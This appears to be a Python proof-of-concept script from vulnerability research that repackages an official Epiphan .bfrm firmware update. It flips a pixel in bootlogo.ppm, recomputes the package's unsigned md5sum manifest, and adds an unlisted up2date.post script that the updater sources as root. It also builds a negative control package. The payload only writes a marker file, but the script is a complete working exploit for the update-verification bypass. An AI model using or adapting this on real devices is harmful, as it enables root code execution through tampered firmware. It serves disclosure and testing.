#!/usr/bin/env python3
"""Build two crafted Epiphan .bfrm packages from the official one (read-only input).

usage: python3 -I build_poc.py <official.bfrm> <outdir>

1. b05-06-poc.bfrm      - every member byte-identical to the official package except
                           * bootlogo.ppm: one pixel byte flipped, MD5 line recomputed in the
                             package's own md5sum manifest  (listed file, no signature needed)
                           * up2date.post: NEW file, absent from the md5sum manifest
                             (never checked by "md5sum -c", sourced as root by up2date line 224)
2. b05-06-control.bfrm  - negative control: small members only, bootlogo.ppm modified but the
                           manifest NOT recomputed -> must be rejected with "Failed to verify firmware".
Python 3.11 stdlib only.
"""
import hashlib
import io
import sys
import tarfile
from pathlib import Path

src = Path(sys.argv[1])
out = Path(sys.argv[2])
out.mkdir(parents=True, exist_ok=True)

POST = """#!/bin/sh
# B05-06 proof-of-concept payload. This file is NOT listed in the package's md5sum manifest.
# /etc/scripts/unlocked/up2date line 224 sources it as root after the files were moved to /boot.
echo "B05-06-POC up2date.post: running as $(id) on $(cat /proc/sys/kernel/hostname), uptime $(cut -d' ' -f1 /proc/uptime)s"
mount -o remount,rw /boot
echo "up2date.post ran as $(id -u) (uid) at $(cut -d' ' -f1 /proc/uptime)s uptime, kernel $(uname -r)" > /boot/b05-06-poc-post-ran.txt
mount -o remount,ro /boot
echo "B05-06-POC up2date.post: marker written to /boot/b05-06-poc-post-ran.txt: $(cat /boot/b05-06-poc-post-ran.txt)"
"""


def md5(b):
    return hashlib.md5(b).hexdigest()


members = {}
with tarfile.open(src, "r:") as tf:
    for m in tf.getmembers():
        members[m.name] = (m, tf.extractfile(m).read())

names = sorted(members)
assert names == ["VERSIONS", "bootlogo.ppm", "grub.cfg", "linux", "md5sum",
                 "rootfs.sfs", "up2date.pre"], names
manifest = members["md5sum"][1].decode()
logo = members["bootlogo.ppm"][1]
assert logo.startswith(b"P6\n")
# Keep the size, flip the last pixel byte: still a valid PPM image, different content.
logo_mod = logo[:-1] + bytes([logo[-1] ^ 0xFF])
manifest_mod = "".join(
    "%s  bootlogo.ppm\n" % md5(logo_mod) if line.split()[-1] == "bootlogo.ppm" else line
    for line in manifest.splitlines(keepends=True))

(out / "up2date.post").write_text(POST)
(out / "md5sum.official").write_text(manifest)
(out / "md5sum.poc").write_text(manifest_mod)
(out / "bootlogo.ppm.official.md5").write_text(md5(logo) + "\n")


def emit(path, items):
    """items: list of (name, mode, mtime, data). GNU tar format like the vendor package."""
    with tarfile.open(path, "w", format=tarfile.GNU_FORMAT) as tf:
        for name, mode, mtime, data in items:
            ti = tarfile.TarInfo(name)
            ti.size, ti.mode, ti.mtime, ti.uid, ti.gid, ti.uname, ti.gname = \
                len(data), mode, mtime, 0, 0, "root", "root"
            tf.addfile(ti, io.BytesIO(data))


def pack(name, data):
    m = members[name][0]
    return (name, m.mode, m.mtime, data)


# 1) PoC package
emit(out / "b05-06-poc.bfrm", [
    pack("VERSIONS", members["VERSIONS"][1]),
    pack("bootlogo.ppm", logo_mod),
    pack("grub.cfg", members["grub.cfg"][1]),
    pack("linux", members["linux"][1]),
    pack("md5sum", manifest_mod.encode()),
    pack("rootfs.sfs", members["rootfs.sfs"][1]),
    pack("up2date.pre", members["up2date.pre"][1]),
    ("up2date.post", 0o755, members["up2date.pre"][0].mtime, POST.encode()),
])

# 2) negative control: stale manifest entry for the modified bootlogo.ppm
control_manifest = "".join(l for l in manifest.splitlines(keepends=True)
                           if l.split()[-1] not in ("linux", "rootfs.sfs"))
emit(out / "b05-06-control.bfrm", [
    pack("VERSIONS", members["VERSIONS"][1]),
    pack("bootlogo.ppm", logo_mod),
    pack("grub.cfg", members["grub.cfg"][1]),
    pack("md5sum", control_manifest.encode()),
    pack("up2date.pre", members["up2date.pre"][1]),
])

print("official package sha256 :", hashlib.sha256(src.read_bytes()).hexdigest())
print("bootlogo.ppm official md5:", md5(logo), " size", len(logo))
print("bootlogo.ppm modified md5:", md5(logo_mod), " size", len(logo_mod),
      "(last byte 0x%02x -> 0x%02x)" % (logo[-1], logo_mod[-1]))
print("official manifest vs PoC manifest:")
for a, b in zip(manifest.splitlines(), manifest_mod.splitlines()):
    print("   %-40s  %s  %s" % (a, b, "" if a == b else "<-- changed"))
print("up2date.post listed in PoC manifest:", "up2date.post" in manifest_mod)
for p in sorted(out.glob("*.bfrm")):
    print("%-26s %10d bytes  sha256 %s" % (p.name, p.stat().st_size,
                                           hashlib.sha256(p.read_bytes()).hexdigest()))
    with tarfile.open(p) as tf:
        for m in tf.getmembers():
            print("      %-14s %9d  mode %04o" % (m.name, m.size, m.mode))
